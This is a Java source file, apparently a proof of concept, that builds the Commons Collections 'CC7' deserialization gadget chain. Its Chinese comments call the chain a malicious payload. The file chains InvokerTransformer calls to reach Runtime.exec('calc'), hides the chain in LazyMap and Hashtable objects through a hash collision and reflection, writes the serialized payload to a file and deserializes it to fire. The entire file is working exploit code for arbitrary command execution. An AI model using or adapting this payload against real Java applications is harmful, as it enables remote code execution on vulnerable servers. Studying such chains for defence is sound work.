package org.example;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;

public class CC7 {

    public static void main(String[] args) throws Exception {
        // 1. 真正的恶意 Transformer 数组
        Transformer[] actualTransformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };

        // 2. 用一个空数组初始化 ChainedTransformer，防止本地 put 时爆鱼
        ChainedTransformer chainedTransformer = new ChainedTransformer(new Transformer[]{});

        Map innerMap1 = new HashMap();
        Map innerMap2 = new HashMap();

        // 3. 两个 LazyMap 共享这个空的 chainedTransformer
        Map lazyMap1 = LazyMap.decorate(innerMap1, chainedTransformer);
        lazyMap1.put("yy", 1);

        Map lazyMap2 = LazyMap.decorate(innerMap2, chainedTransformer);
        lazyMap2.put("zZ", 1);

        // 4. 装入 Hashtable
        Hashtable hashtable = new Hashtable();
        hashtable.put(lazyMap1, 1);
        hashtable.put(lazyMap2, 2); // 这一步由于哈希碰撞，会使 lazyMap2 内部多生成一个 "yy" 键

        // 5. 关键：在反射注入前，立刻移除 lazyMap2 中由于 put 碰撞意外生成的 "yy"
        // 确保反序列化时，lazyMap2 依然不包含 "yy"，从而触发 lazyMap 的 factory.transform()
        lazyMap2.remove("yy");

        // 6. 通过反射，将真正的恶意链注入到 ChainedTransformer 内部的 iTransformers 字段
        Class<?> chainedTransformerClass = chainedTransformer.getClass();
        Field iTransformersField = chainedTransformerClass.getDeclaredField("iTransformers");
        iTransformersField.setAccessible(true);
        iTransformersField.set(chainedTransformer, actualTransformers);

        // 7. 序列化
        String filename = "cc7_perfect.ser";
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(filename));
        oos.writeObject(hashtable);
        oos.close();
        System.out.println("[*] Payload 序列化成功！");

        // 8. 反序列化触发
        System.out.println("[*] 正在执行反序列化...");
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        ois.readObject();
        ois.close();
    }
}